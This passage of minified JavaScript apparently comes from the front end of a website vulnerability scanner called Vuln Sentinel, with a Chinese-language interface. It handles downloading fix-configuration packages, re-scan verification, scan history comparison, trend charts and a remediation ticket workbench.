'+k(i.message||String(i))+"</p></div>")}}function Io(e){or=e,document.querySelectorAll(".lang-tab").forEach(function(t){t.dataset.lang===e?t.className="fixer-btn primary lang-tab active":t.className="fixer-btn secondary lang-tab"}),Ye&&Oi(Ye,ce?ce.score:0)}function To(e,t){t=t||"fix-",["nginx","apache","express","flask","spring_boot","cloudflare"].forEach(function(s){let r=document.getElementById(t+"tab-"+s),a=document.getElementById(t+"content-"+s);r&&a&&(s===e?(r.style.background="var(--primary)",r.style.color="#fff",r.style.borderColor="var(--primary)",a.style.display="block"):(r.style.background="transparent",r.style.color="var(--text-secondary)",r.style.borderColor="var(--border)",a.style.display="none"))})}function Yi(e){return Array.isArray(e)?e.map(function(t){return typeof t=="string"?t:t&&typeof t=="object"?t.code||"":String(t)}).join(`

`):""}function Lo(e){if(!Ye)return;let t=Yi(Ye[e]||[]);Pt(t),z("已复制 "+e+" 修复代码")}function Ao(e){if(!Ye)return;let t=Yi(Ye[e]||[]),s="security-fix."+({nginx:"conf",python:"py",nodejs:"js",apache:"conf"}[e]||"txt"),r=new Blob([t],{type:"text/plain"}),a=URL.createObjectURL(r),o=document.createElement("a");o.href=a,o.download=s,document.body.appendChild(o),o.click(),document.body.removeChild(o),URL.revokeObjectURL(a),z("已下载 "+s)}async function Bo(){if(!ce){z("请先完成扫描");return}let e=Ye||_r(ce.findings),t=["nginx","apache","express","flask","spring_boot","cloudflare","python","nodejs"],i=new ma,s={product:"Vuln Sentinel",package_type:"repair_configuration_package",target:ce.url||"",generated_at:new Date().toISOString(),generated_at_local:new Date().toLocaleString("zh-CN"),scan_id:ce.scan_id||null,score:typeof ce.score=="number"?ce.score:null,findings:Array.isArray(ce.findings)?ce.findings.length:0,version:"Vuln Sentinel"};i.file("manifest.json",JSON.stringify(s,null,2)),i.file("README.txt",["Vuln Sentinel 修复配置包","目标: "+(ce.url||""),"生成时间: "+new Date().toLocaleString("zh-CN"),"","内容结构:","- manifest.json: 包信息与扫描摘要","- README.txt: 使用说明","- 各平台 .txt: 对应平台的修复片段","","说明:","- 如果某个平台文件为空，表示当前扫描结果暂未生成对应配置","- 请优先查看报告中的漏洞证据和修复说明"].join(`
`));let r=!1;t.forEach(function(l){let u=e&&e[l]?e[l]:[],g=u.length===0?`暂无适用配置片段
`:Yi(u)+`
`;u.length>0&&(r=!0),i.file(l+".txt",g)}),r||i.file("USAGE.txt",`当前扫描结果没有直接生成平台配置片段。请先查看报告中的漏洞证据与建议，再重新生成修复包。
`);let a=await i.generateAsync({type:"blob"}),o=URL.createObjectURL(a),n=document.createElement("a");n.href=o,n.download="vuln-sentinel-fixes-"+pt(ce.url)+".zip",document.body.appendChild(n),n.click(),document.body.removeChild(n),URL.revokeObjectURL(o),z("修复配置包已下载")}function Oo(){if(!ce){z("请先完成扫描");return}let e=ce.url;if(!e){z("无法获取扫描 URL");return}let t=document.getElementById("verify-fix-btn");t&&(t.disabled=!0,t.textContent="验证中..."),z("正在重新扫描验证修复效果..."),_s({url:e}).then(function(i){if(t&&(t.disabled=!1,t.textContent="验证修复效果"),di(i)){z(ii(i),"error"),je();return}if(i.success){let s=ce.score,r=i.new_score,a="重新扫描完成！评分: "+s+" → "+r;r>s?a+=" (提升 "+(r-s)+" 分)":r<s?a+=" (下降 "+(s-r)+" 分)":a+=" (无变化)",z(a);let o=(ce.findings||[]).map(function(g){return g.name}),n=(i.new_findings||[]).map(function(g){return g.name}),l=o.filter(function(g){return n.indexOf(g)===-1}).length;l>0&&z("已修复 "+l+" 个安全问题");let u=Object.assign({},ce,{score:i.new_score,risk_level:i.new_risk_level,findings:i.new_findings});ce=u,jt(u),Ae("result"),je()}else z("验证失败: "+We(i),"error")}).catch(function(i){t&&(t.disabled=!1,t.textContent="验证修复效果"),ve(i,"验证扫描出错: "+i.message)})}function Sr(e){Qi()}function Mo(){confirm("确定要清空所有扫描历史吗？此操作不可恢复。")&&hs().then(function(e){return e.json()}).then(function(e){z("已清空 "+(e.deleted||0)+" 条扫描历史"),Qi(),St()}).catch(function(e){z(ye(e)?"登录已过期，请重新登录后再试":"清空失败，请检查网络","error")})}function Ro(){ht=!ht,He=[];let e=document.getElementById("history-compare-bar");e&&(e.style.display=ht?"flex":"none"),Er(),St(ui)}function Fo(){ht=!1,He=[];let e=document.getElementById("history-compare-bar");e&&(e.style.display="none"),St(ui)}function Po(e){let t=He.indexOf(e);if(t>=0)He.splice(t,1);else{if(He.length>=2){z("最多选择 2 条记录进行对比");return}He.push(e)}Er(),St(ui)}function Er(){let e=document.getElementById("history-compare-count"),t=document.getElementById("history-compare-btn");e&&(e.textContent=String(He.length)),t&&(t.disabled=He.length!==2)}function Ho(){if(He.length!==2){z("请选择 2 条记录");return}_t(50).then(function(e){let t=(e.data||e).history||[],i=t[He[0]],s=t[He[1]];if(!i||!s){z("记录不存在");return}let r=jo(i,s),a='<div class="card" style="margin-bottom:16px">';a+='<div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:12px">',a+='<div class="card-title"> 历史对比</div>',a+='<button class="fixer-btn secondary" style="height:32px;padding:0 12px;font-size:12px" onclick="cancelHistoryCompare()">关闭</button>',a+="</div>",a+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-bottom:12px">',a+='<div style="background:var(--bg);border-radius:2px;padding:10px;text-align:center">',a+='<div style="font-size:12px;color:var(--text-secondary)">'+k(i.created_at||i.time||"")+"</div>",a+='<div style="font-size:24px;font-weight:800;color:'+bt(i.score)+'">'+(i.score||0)+"</div>",a+="</div>",a+='<div style="background:var(--bg);border-radius:2px;padding:10px;text-align:center">',a+='<div style="font-size:12px;color:var(--text-secondary)">'+k(s.created_at||s.time||"")+"</div>",a+='<div style="font-size:24px;font-weight:800;color:'+bt(s.score)+'">'+(s.score||0)+"</div>",a+="</div>",a+="</div>",a+='<div style="font-size:13px;margin-bottom:8px">分数变化：'+(r.scoreDelta>0?"+":"")+r.scoreDelta+" "+(r.scoreDelta>0||r.scoreDelta<0?"":"->")+"</div>",r.newIssues.length&&(a+='<div style="font-size:12px;color:var(--danger);margin-bottom:6px">新增问题（'+r.newIssues.length+"）</div>",r.newIssues.forEach(function(n){a+='<div style="font-size:12px;padding:4px 8px;background:rgba(199,84,80,0.08);border-radius:2px;margin-bottom:4px">'+k(n.name||n)+"</div>"})),r.fixedIssues.length&&(a+='<div style="font-size:12px;color:var(--success);margin-bottom:6px;margin-top:8px"> 已修复问题（'+r.fixedIssues.length+"）</div>",r.fixedIssues.forEach(function(n){a+='<div style="font-size:12px;padding:4px 8px;background:rgba(115,201,144,0.08);border-radius:2px;margin-bottom:4px">'+k(n.name||n)+"</div>"})),!r.newIssues.length&&!r.fixedIssues.length&&(a+='<div style="font-size:12px;color:var(--text-secondary);text-align:center">两次扫描结果一致，无变化</div>'),a+="</div>";let o=ct("scan-history-list");o&&(o.innerHTML=a),$e("history-pagination","none")}).catch(function(e){z(ye(e)?"登录已过期，请重新登录后再对比":"加载失败",ye(e)?"warn":"error")})}function jo(e,t){let i=(e.findings||[]).map(function(o){return o.name||o}),s=(t.findings||[]).map(function(o){return o.name||o}),r=[],a=[];return s.forEach(function(o){i.indexOf(o)===-1&&r.push({name:o})}),i.forEach(function(o){s.indexOf(o)===-1&&a.push({name:o})}),{scoreDelta:(t.score||0)-(e.score||0),newIssues:r,fixedIssues:a}}function zr(e){let t=document.getElementById("history-trend-wrap"),i=document.getElementById("history-trend-chart");if(!t||!i)return;let s=e.slice(0,5).reverse();if(s.length<2){t.style.display="none";return}t.style.display="block";let r=i.clientWidth||300,a=60,o=4,n=100,l=s.map(function(c,p){let v=o+p/(s.length-1)*(r-o*2),b=a-o-(c.score||0)/n*(a-o*2);return{x:Math.round(v),y:Math.round(b),score:c.score||0}}),u='<svg width="'+r+'" height="'+a+'" style="overflow:visible">';u+='<line x1="'+o+'" y1="'+a/2+'" x2="'+(r-o)+'" y2="'+a/2+'" stroke="var(--border)" stroke-width="1" stroke-dasharray="2,2"/>';let g=l.map(function(c,p){return(p===0?"M":"L")+c.x+","+c.y}).join(" ");u+='<path d="'+g+'" fill="none" stroke="var(--primary)" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>',l.forEach(function(c){let p=c.score>=75?"#73c990":c.score>=50?"#f0a732":"#c75450";u+='<circle cx="'+c.x+'" cy="'+c.y+'" r="3" fill="'+p+'"/>'}),u+="</svg>",i.innerHTML=u}function St(e){e=e||1,ui=e;let t=ct("scan-history-list");if(t){if(!le()){t.innerHTML='<p style="text-align:center;color:var(--text-lighter);padding:20px 0">请先登录查看扫描历史</p>',$e("history-pagination","none");return}t.innerHTML='<p style="text-align:center;color:var(--text-lighter);padding:20px 0">正在读取扫描历史...</p>',_t(50).then(function(i){let s=(i.data||i).history||[];if(s.length===0){t.innerHTML=`<div style="text-align:center;color:var(--text-lighter);padding:30px 0"><div style="font-size:13px">暂无扫描记录</div><div style="font-size:12px;margin-top:6px">点首页「开始体检」试试</div><div style="margin-top:12px"><button class="fixer-btn primary" onclick="navigateTo('scan')">开始体检</button></div></div>`,$e("history-pagination","none");let l=document.getElementById("history-trend-wrap");l&&(l.style.display="none");return}zr(s);let r=Math.ceil(s.length/ki),a=(e-1)*ki,o=s.slice(a,a+ki),n="";ht||(n+='<div style="text-align:right;margin-bottom:8px">',n+='<button class="fixer-btn secondary" style="height:28px;padding:0 10px;font-size:12px" onclick="toggleHistoryCompareMode()"> 对比模式</button>',n+="</div>"),o.forEach(function(l,u){let g=a+u,c=l.score>=75?"var(--success)":l.score>=50?"var(--warning)":"var(--danger)",p=(s[g+1]||{}).score,v="";if(typeof p=="number"&&(v=(l.score||0)>p?' <span style="color:var(--success);font-size:12px"></span>':(l.score||0)<p?' <span style="color:var(--danger);font-size:12px"></span>':' <span style="color:var(--text-lighter);font-size:12px">-></span>'),ht){let b=He.indexOf(g)>=0?"checked":"";n+='<label class="menu-item" style="margin-bottom:6px;cursor:pointer;display:flex;align-items:center;gap:10px">',n+='<input type="checkbox" '+b+' onchange="onHistorySelect('+g+')" style="width:16px;height:16px;accent-color:var(--primary)">',n+='<div style="flex:1">',n+='<div style="font-weight:600;font-size:14px">'+k(l.url||l.host||"")+"</div>",n+='<div style="font-size:12px;color:var(--text-light)">'+k(l.created_at||l.time||"")+" &middot; 发现 "+(l.findings_count||0)+" 个问题</div>",n+="</div>",n+='<div style="font-size:20px;font-weight:800;color:'+c+'">'+(l.score||0)+v+"</div>",n+="</label>"}else n+='<div class="menu-item" style="margin-bottom:6px;cursor:pointer" onclick="restoreScanFromHistory('+g+')" role="button" tabindex="0" aria-label="恢复 '+k(l.url||l.host||"")+' 的扫描结果">',n+='<div style="flex:1">',n+='<div style="font-weight:600;font-size:14px">'+k(l.url||l.host||"")+"</div>",n+='<div style="font-size:12px;color:var(--text-light)">'+k(l.created_at||l.time||"")+" &middot; 发现 "+(l.findings_count||0)+" 个问题</div>",n+="</div>",n+='<div style="font-size:20px;font-weight:800;color:'+c+'">'+(l.score||0)+v+"</div>",n+="</div>"}),t.innerHTML=n,$i("history-pagination",e,r,"renderScanHistory")}).catch(function(i){if(ye(i)){t.innerHTML='<p style="text-align:center;color:var(--text-lighter);padding:20px 0">登录后可查看扫描历史</p>',$e("history-pagination","none");let s=document.getElementById("history-trend-wrap");s&&(s.style.display="none");return}t.innerHTML='<p style="text-align:center;color:var(--danger);padding:20px 0">加载失败，请检查网络</p>'})}}function No(e){_t(50).then(function(t){let i=(t.data||t).history||[];if(!i[e])return;let s=i[e];Ae("scan");let r=document.getElementById("scan-url");r&&(r.value=s.url||""),z('已填入历史网址，点击"下一步"重新扫描')}).catch(function(t){z(ye(t)?"登录已过期，请重新登录后再查看历史":"加载历史记录失败",ye(t)?"warn":"error")})}function Qi(){if(!le()){qe(document.getElementById("stat-scan-count"),null),qe(document.getElementById("stat-avg-score"),null),qe(document.getElementById("stat-fixed-count"),null);return}_t(50).then(function(e){let t=e&&e.data||e||{},i=t.history||[],s=t.stats||{scan_count:i.length,fixed_count:0},r=document.getElementById("stat-scan-count"),a=document.getElementById("stat-avg-score"),o=document.getElementById("stat-fixed-count");qe(r,s.scan_count||i.length,"var(--primary)");let n=null;if(i.length>0){let l=i.reduce(function(u,g){return u+(g.score||0)},0);n=Math.round(l/i.length)}qe(a,n,n===null?null:bt(n)),qe(o,s.fixed_count||0,"#73c990")}).catch(function(){})}window.startScanDirect=Ji;window.startScan=Ki;window.updateScanStartState=mt;window.dismissHomeOnboarding=Ua;window.downloadAuditReport=Ga;window.runAuditWorkbench=Va;window.fillAuditTargetFromScan=Za;window.goVerifyStep2=co;window.cancelScan=ho;window.quickDemo=oo;window.showFullScanDetail=lo;window.downloadReport=ja;window.toggleReportDropdown=Da;window.showBatchScanModal=no;window.closeBatchScanModal=ro;window.doBatchScan=so;window.copyToken=go;window.selectVerifyMethod=po;window.confirmVerification=fo;window.skipVerification=uo;window.loadPublicDemo=Xa;window.goToFixerWithScanResult=Co;window.switchFixLang=Io;window.clearScanHistory=Mo;window.renderScanHistory=St;window.renderMonitorTargets=fi;window.cancelHistoryCompare=Fo;window.doHistoryCompare=Ho;window.addMonitorTarget=Pa;window.scanRedirectTarget=wo;window.copyFixCode=ao;window.renderResult=jt;window.selectFinding=kr;window.toggleFinding=So;window.shareResult=ko;window.showPdfDownloadTip=_o;window.restoreScanFromHistory=No;window.updateProfileStats=Qi;window.renderScanHistory=St;window.renderMonitorTargets=fi;window.renderHistoryTrendChart=zr;window.toggleHistoryCompareMode=Ro;window.onHistorySelect=Po;window.removeMonitorTarget=Ha;window.generateFixFromResult=Eo;window.verifyFix=Oo;window.downloadAllFixes=Bo;window.downloadFixCode=Ao;window.copyFixCodeByLang=Lo;window.switchFixPlatform=To;window.switchPublicFixTab=Ka;window.doPublicDemoFix=Ya;window.renderFixComparison=gr;window.showAutoFixDialog=Qa;window.closeAutoFixDialog=eo;window.executeAutoFix=to;window.retryScan=xo;window.retryScanWithUrl=bo;window.backToScanInput=yo;window.calculateScore=vo;window.loadDashboard=Wa;window.renderRadarChart=lr;window.buildRadarSvg=wr;window.animateScoreProgress=dr;window.simulateCSRF=Ma;window.simulateXSS=Ra;window.simulateClickjacking=Fa;window.updateStage=ai;window.animateStages=br;window.finishStages=Xe;window.startProgressAnimation=yr;window.stopProgressAnimation=Bi;window.setScanProgress=xr;window.updateScanCreditsHint=ur;window.loadTrendChart=function(e){e=e||30;let t=document.getElementById("trend-chart");if(!t)return;document.querySelectorAll(".trend-range").forEach(function(s){let r=parseInt(s.getAttribute("data-days"),10)===e;s.style.background=r?"#4b6eaf":"#45494a",s.style.color=r?"#fff":"#808080",s.style.borderColor=r?"#4b6eaf":"#555555"});let i=new Date;i.setDate(i.getDate()-e),i.setHours(0,0,0,0),ks(null,e).then(function(s){if(!s||!s.success){Tt(!1),t.classList.add("is-empty"),t.innerHTML="<span>暂无趋势数据</span>";return}let r=s.data&&s.data.series?s.data.series:{},a=Object.keys(r);if(a.length===0){Tt(!1),t.classList.add("is-empty"),t.innerHTML="<span>扫描几个目标后，即可查看分数变化趋势。</span>";return}let o={},n=0;if(a.forEach(function(g){(r[g]||[]).forEach(function(c){let p=c.time?c.time.replace(" ","T"):"",v=new Date(p);if(!v||isNaN(v.getTime())||v<i)return;n++;let b=p.split("T")[0];o[b]||(o[b]={sum:0,count:0}),o[b].sum+=typeof c.score=="number"?c.score:parseInt(c.score,10)||0,o[b].count++})}),n===0){Tt(!1),t.classList.add("is-empty"),t.innerHTML="<span>扫描几个目标后，即可查看分数变化趋势。</span>";return}let l=Object.keys(o).sort(),u=l.map(function(g){return Math.round(o[g].sum/o[g].count)});t.classList.remove("is-empty"),Tt(!0),t.innerHTML=Do(u,l)}).catch(function(){Tt(!1),t.classList.add("is-empty"),t.innerHTML=le()?"<span>加载趋势失败，请稍后重试</span>":"<span>登录后可查看风险趋势。</span>"})};function Do(e,t,i){if(!e||e.length===0)return"<span>暂无数据</span>";let s=640,r=120,a={top:10,right:10,bottom:24,left:30},o=s-a.left-a.right,n=r-a.top-a.bottom,l=Math.max(0,Math.min.apply(null,e)-5),g=Math.min(100,Math.max.apply(null,e)+5)-l||1;function c(M){return a.left+M/(e.length-1||1)*o}function p(M){return a.top+n-(M-l)/g*n}let v="M"+e.map(function(M,D){return c(D).toFixed(1)+" "+p(M).toFixed(1)}).join(" L"),b=v+" L"+c(e.length-1).toFixed(1)+" "+(r-a.bottom).toFixed(1)+" L"+c(0).toFixed(1)+" "+(r-a.bottom).toFixed(1)+" Z",h=e.map(function(M,D){return'<circle cx="'+c(D).toFixed(1)+'" cy="'+p(M).toFixed(1)+'" r="2.5" fill="#4b6eaf"/>'}).join(""),m=t[0]?t[0].slice(5):"",y=t[t.length-1]?t[t.length-1].slice(5):"",x=e[e.length-1],w=c(e.length-1),I=p(x),C='<rect x="'+(w-16)+'" y="'+(I-18)+'" width="32" height="14" rx="2" fill="#4b6eaf"/>',P='<text x="'+w+'" y="'+(I-8)+'" text-anchor="middle" font-size="9" fill="#fff">'+x+"</text>";return'<svg viewBox="0 0 '+s+" "+r+'" style="width:100%;height:100%"><defs><linearGradient id="trendGrad" x1="0" y1="0" x2="0" y2="1"><stop offset="0%" stop-color="#4b6eaf" stop-opacity="0.35"/><stop offset="100%" stop-color="#4b6eaf" stop-opacity="0.05"/></linearGradient></defs><rect x="'+a.left+'" y="'+a.top+'" width="'+o+'" height="'+n+'" fill="rgba(0,0,0,0.1)" rx="2"/><path d="'+b+'" fill="url(#trendGrad)"/><path d="'+v+'" fill="none" stroke="#4b6eaf" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>'+h+C+P+'<text x="'+a.left+'" y="'+(r-6)+'" font-size="10" fill="#808080">'+k(m)+'</text><text x="'+(s-a.right)+'" y="'+(r-6)+'" text-anchor="end" font-size="10" fill="#808080">'+k(y)+"</text></svg>"}window.addEventListener("load",function(){At();let e=document.getElementById("scan-url");e&&e.addEventListener("input",At);let t=document.getElementById("auth-check-step1");t&&t.addEventListener("change",At);let i=document.getElementById("auth-check");i&&i.addEventListener("change",At)});function $o(e){let t=Object.assign({},e);const i=new Set;return{getState(){return t},setState(s){t=Object.assign({},t,s),i.forEach(function(r){try{r(t)}catch(a){console.error("store subscriber error:",a)}})},subscribe(s){return i.add(s),function(){i.delete(s)}}}}const xe=$o({tickets:[],ticketFilter:"pending",ticketCollaborators:[],user:null});async function Uo(){const e=await Promise.all([Es(),Cs().catch(function(){return{members:[]}})]),t=e[0],i=e[1],s=t&&t.data?t.data:t,r=i&&i.data?i.data:i,a=s&&s.tickets?s.tickets:[],o=r&&r.members?r.members:[];return xe.setState({tickets:a,ticketCollaborators:o}),t}function qo(e){xe.setState({ticketFilter:e})}function wn(){return xe.getState().tickets||[]}function Wo(){const e=xe.getState();return e.tickets.filter(function(t){return t.status===e.ticketFilter})}function ut(e){return xe.getState().tickets.find(function(i){return i.id===e})||null}async function Zo(e,t){const i=await Ht(e,{status:t}),r=xe.getState().tickets.map(function(a){return a.id===e?Object.assign({},a,{status:t}):a});return xe.setState({tickets:r}),i}async function Vo(e,t){const i=await Ht(e,{notes:t}),r=xe.getState().tickets.map(function(a){return a.id===e?Object.assign({},a,{notes:t}):a});return xe.setState({tickets:r}),i}async function Go(e,t){const i=await Ht(e,{owner:t}),r=xe.getState().tickets.map(function(a){return a.id===e?Object.assign({},a,{owner:t}):a});return xe.setState({tickets:r}),i}async function Xo(e,t){const i=await Ht(e,t),r=xe.getState().tickets.map(function(a){return a.id===e?Object.assign({},a,t):a});return xe.setState({tickets:r}),i}async function Jo(e){const t=await $n(e),s=xe.getState().tickets.filter(function(r){return r.id!==e});return xe.setState({tickets:s}),t}async function Ko(e,t){const i=[];for(let a=0;a<e.length;a++)i.push(await Ht(e[a],{status:t}));const r=xe.getState().tickets.map(function(a){return e.indexOf(a.id)!==-1?Object.assign({},a,{status:t}):a});return xe.setState({tickets:r}),i}async function Yo(e){const t=[];for(let r=0;r<e.length;r++)t.push(await $n(e[r]));const s=xe.getState().tickets.filter(function(r){return e.indexOf(r.id)===-1});return xe.setState({tickets:s}),t}async function Qo(e){const t=await we("/api/fix-tickets/"+e+"/verify",{rescan:!0});return xe.setState({lastVerifiedAt:Date.now()}),t}async function el(e,t){return zs(e,t)}const nt={severityClass:function(e){return e==="high"||e==="critical"?"high":e==="medium"?"medium":"low"},severityLabel:function(e){return{critical:"严重",high:"高危",medium:"中危",low:"低危"}[e]||e},statusLabel:function(e){return{pending:"待修复",confirmed:"已确认",applying:"应用中",in_progress:"修复中",fixed:"已修复",failed:"修复失败",rolled_back:"已回滚",ignored:"已忽略"}[e]||e}};let kn=!1;function en(e,t){const i=String((e==null?void 0:e.status)||"").toLowerCase(),s=String((e==null?void 0:e.severity)||"").toLowerCase(),r=Array.isArray(t)?t:[],a=r.filter(g=>g.status==="done").length,o=r.find(g=>g.status==="failed"),n=[...r].reverse().find(g=>g.status==="done"&&g.time);let l="工单已进入整改流程，建议继续推进修复与复测。",u="先确认修复方案，再安排应用和复测。";return i==="fixed"?(l="工单已完成修复闭环，建议保留复测记录与变更证据。",u="归档本次修复结果，并将同类问题纳入后续版本基线。"):i==="failed"?(l="本次修复未通过验证，需要回看失败原因后重新推进。",u="优先检查变更是否完整生效，再安排二次修复和复测。"):i==="rolled_back"?(l="当前工单已回滚，建议先恢复稳定状态再评估新的修复方案。",u="确认回滚影响范围，补齐更稳的修复计划后再重新应用。"):i==="applying"||i==="in_progress"?(l="修复正在推进中，当前重点是确认变更落地并尽快复测。",u="等待配置或代码变更生效后，立即发起复测验证。"):i==="confirmed"&&(l="问题已确认，建议尽快进入实施阶段，避免风险长期暴露。",u="将修复动作落到配置、代码或访问控制上，并保留变更记录。"),(s==="critical"||s==="high")&&i!=="fixed"&&(u="该项等级较高，建议优先安排处理窗口并同步复测计划。"),{headline:l,nextStep:u,progressText:"已完成 "+a+"/"+r.length+" 个闭环阶段",latestTime:n?n.time:"",failedLabel:o?o.label:""}}function Cr(e){return(Array.isArray(e)?e:[]).map(function(i){const s=en(i,[]);return["工单 #"+i.id,"名称: "+(i.finding_name||""),"等级: "+(nt.severityLabel(i.severity)||i.severity||""),"状态: "+(nt.statusLabel(i.status)||i.status||""),"负责人: "+(i.owner||"未指定"),"处理人: "+(i.assignee||"未指定"),"复核人: "+(i.reviewer||"未指定"),"来源 URL: "+(i.url||""),"备注: "+(i.notes||"无"),"闭环摘要: "+s.headline,"下一步: "+s.nextStep].join(`
`)}).join(`

--------------------

`)}function tl(e){if(kn)return;kn=!0;const t=document.body;t&&(t.addEventListener("click",il),t.addEventListener("change",nl))}function il(e){if(e.target.closest(".ticket-checkbox")||e.target.closest(".ticket-check"))return;const t=e.target.closest("[data-action]");if(!t)return;const i=t.dataset.action,s=t.dataset.id?parseInt(t.dataset.id,10):null,r=t.dataset.status||null;switch(i){case"switch-ticket-tab":r&&rl(r);break;case"show-detail":s&&Et(s);break;case"verify":s&&yl(s);break;case"edit-notes":s&&ul(s);break;case"open-fixer":s&&Lr(s);break;case"open-report":s&&vl(s);break;case"copy-summary":s&&hl(s);break;case"edit-owner":s&&fl(s);break;case"edit-collaborators":s&&gl(s);break;case"export-ticket":s&&ml(s);break;case"delete":s&&pl(s);break;case"batch-update":r&&ol(r);break;case"batch-delete":ll();break;case"batch-export":dl();break;case"toggle-select-all":Tr(t);break}}function nl(e){const t=e.target;if(t.classList.contains("ticket-checkbox")){tn();return}const i=t.closest("[data-action]");if(!i)return;const s=i.dataset.action,r=i.dataset.id?parseInt(i.dataset.id,10):null;switch(s){case"change-status":r&&cl(r,t.value);break;case"toggle-select-all":Tr(t);break}}function rl(e){qo(e),document.querySelectorAll(".ticket-tab").forEach(function(t){t.classList.toggle("active",t.dataset.status===e)}),Ir()}function et(){if(!le()){_n();return}return Uo().then(function(){Ir()}).catch(function(e){if(ye(e)){_n();return}z("加载工单失败: "+e.message,"error")})}function _n(){$e("ticket-workbench","none"),$e("ticket-empty","block"),$e("ticket-batch-bar","none"),On("ticket-empty",'<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>请先登录查看工单</p></div>')}const sl={pending:"待修复",in_progress:"修复中",fixed:"已修复",ignored:"已忽略"};function al(){let e=wn&&wn()||[],t={pending:0,in_progress:0,fixed:0,ignored:0};e.forEach(function(i){t[i.status]!==void 0&&(t[i.status]+=1)}),document.querySelectorAll(".ticket-tab").forEach(function(i){let s=i.dataset.status,r=sl[s];if(!r)return;let a=t[s]||0;i.innerHTML=k(r)+'<span class="ticket-tab-count'+(a===0?" is-zero":"")+'">'+a+"</span>"})}function Ir(){let e=document.getElementById("ticket-list"),t=document.getElementById("ticket-empty"),i=document.getElementById("ticket-batch-bar"),s=document.getElementById("ticket-workbench"),r=document.getElementById("ticket-detail-panel");if(!e)return;al();let a=Wo();if(a.length===0){e.innerHTML="",t&&(t.style.display="block"),i&&(i.style.display="none"),s&&(s.style.display="none"),r&&(r.innerHTML='<div class="ticket-detail-empty">选择左侧工单查看详情</div>');return}t&&(t.style.display="none"),i&&(i.style.display="flex"),s&&(s.style.display="flex");let o="";a.forEach(function(n){let l=nt.severityClass(n.severity),u=nt.severityLabel(n.severity),g=nt.statusLabel(n.status);o+='<tr class="ticket-row" data-action="show-detail" data-id="'+n.id+'">',o+='<td><label class="ticket-check"><input type="checkbox" class="ticket-checkbox" value="'+n.id+'"></label></td>',o+='<td class="ticket-title-cell">'+k(n.finding_name)+"</td>",o+='<td><span class="ticket-severity '+l+'">'+u+"</span></td>",o+='<td><span class="ticket-status-badge">'+g+"</span></td>",o+='<td class="ticket-date-cell">'+(n.created_at||"")+"</td>",o+="</tr>"}),e.innerHTML=o,tn()}function Et(e){let t=ut(e);if(!t)return;let i=document.getElementById("ticket-detail-panel");if(!i)return;let s=nt.severityClass(t.severity),r=nt.severityLabel(t.severity),a=nt.statusLabel(t.status),o='<div class="ticket-detail-header">';o+='<div class="ticket-detail-title">'+k(t.finding_name)+"</div>",o+='<div class="ticket-detail-badges"><span class="ticket-severity '+s+'">'+r+'</span><span class="ticket-status-badge">'+a+"</span></div>",o+="</div>",o+='<div class="ticket-detail-meta">工单 #'+t.id+(t.scan_id?" · 扫描 #"+t.scan_id:"")+" · "+(t.created_at||"")+"</div>",o+='<div class="ticket-owner-bar"><div class="ticket-owner-chip">负责人：'+k(t.owner||"未指定")+"</div>",o+='<div class="ticket-owner-chip">处理人：'+k(t.assignee||"未指定")+"</div>",o+='<div class="ticket-owner-chip">复核人：'+k(t.reviewer||"未指定")+"</div>",o+='<div class="ticket-owner-chip subtle">目标：'+k(t.target_host||t.url||"未记录")+"</div></div>",o+='<div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:8px">',o+='<div style="background:rgba(75,110,175,0.12);color:var(--primary-light);border:1px solid rgba(75,110,175,0.28);padding:4px 10px;border-radius:999px;font-size:12px">建议：'+(t.status==="fixed"?"尽快复测确认":t.status==="failed"?"回看失败原因并回滚":t.status==="applying"?"等待变更生效后复测":"推进修复并保留变更记录")+"</div>",o+='<div style="background:rgba(75,110,175,0.12);color:var(--primary-light);border:1px solid rgba(75,110,175,0.28);padding:4px 10px;border-radius:999px;font-size:12px">优先级：'+r+"</div>",t.finding_type&&(o+='<div style="background:rgba(75,110,175,0.12);color:var(--primary-light);border:1px solid rgba(75,110,175,0.28);padding:4px 10px;border-radius:999px;font-size:12px">类型：'+k(t.finding_type)+"</div>"),o+="</div>";let n=en(t,[]);if(o+='<div class="ticket-closure-card">',o+='<div class="ticket-closure-title">闭环摘要</div>',o+='<div class="ticket-closure-headline">'+k(n.headline)+"</div>",o+='<div class="ticket-closure-progress">'+k(n.progressText)+"</div>",o+='<div class="ticket-closure-next">下一步：'+k(n.nextStep)+"</div>",o+="</div>",o+='<div class="ticket-detail-section"><div class="ticket-detail-label">修复闭环</div>',o+='<div class="ticket-timeline" id="ticket-timeline-'+t.id+'"><div class="ticket-timeline-loading">正在读取时间线...</div></div></div>',o+='<div class="ticket-detail-section"><div class="ticket-detail-label">操作历史</div><div class="ticket-activity-list" id="ticket-activity-'+t.id+'"><div class="ticket-timeline-loading">正在读取操作历史...</div></div></div>',t.fix_code&&(o+='<div class="ticket-detail-section"><div class="ticket-detail-label">修复代码</div><pre class="ticket-detail-code">'+k(t.fix_code)+"</pre></div>"),t.url&&(o+='<div class="ticket-detail-section"><div class="ticket-detail-label">漏洞位置</div><code class="ticket-detail-url">'+k(t.url)+"</code></div>"),t.notes&&(o+='<div class="ticket-detail-section"><div class="ticket-detail-label">备注</div><div class="ticket-detail-notes">'+k(t.notes)+"</div></div>"),t.diff_summary&&t.diff_summary!=="{}")try{let l=JSON.parse(t.diff_summary);o+='<div class="ticket-detail-section"><div class="ticket-detail-label">复测结果</div>',o+='<div class="ticket-diff-summary">',l.verified_fixed&&(o+='<div class="ticket-diff-item success">已验证修复</div>'),l.summary&&(o+='<div class="ticket-diff-stats">消除 '+(l.summary.eliminated_count||0)+" · 新增 "+(l.summary.new_count||0)+" · 保留 "+(l.summary.retained_count||0)+"</div>",o+='<div class="ticket-diff-score">评分变化：'+(l.before_score||0)+" → "+(l.after_score||0)+" ("+(l.score_delta>0?"+":"")+l.score_delta+")</div>"),o+="</div></div>"}catch{}o+='<div class="ticket-detail-actions">',o+='<select class="ticket-status-select" data-action="change-status" data-id="'+t.id+'" title="选择当前修复进度">',o+='<option value="pending"'+(t.status==="pending"?" selected":"")+">待修复</option>",o+='<option value="confirmed"'+(t.status==="confirmed"?" selected":"")+">已确认</option>",o+='<option value="applying"'+(t.status==="applying"?" selected":"")+">应用中</option>",o+='<option value="in_progress"'+(t.status==="in_progress"?" selected":"")+">修复中</option>",o+='<option value="fixed"'+(t.status==="fixed"?" 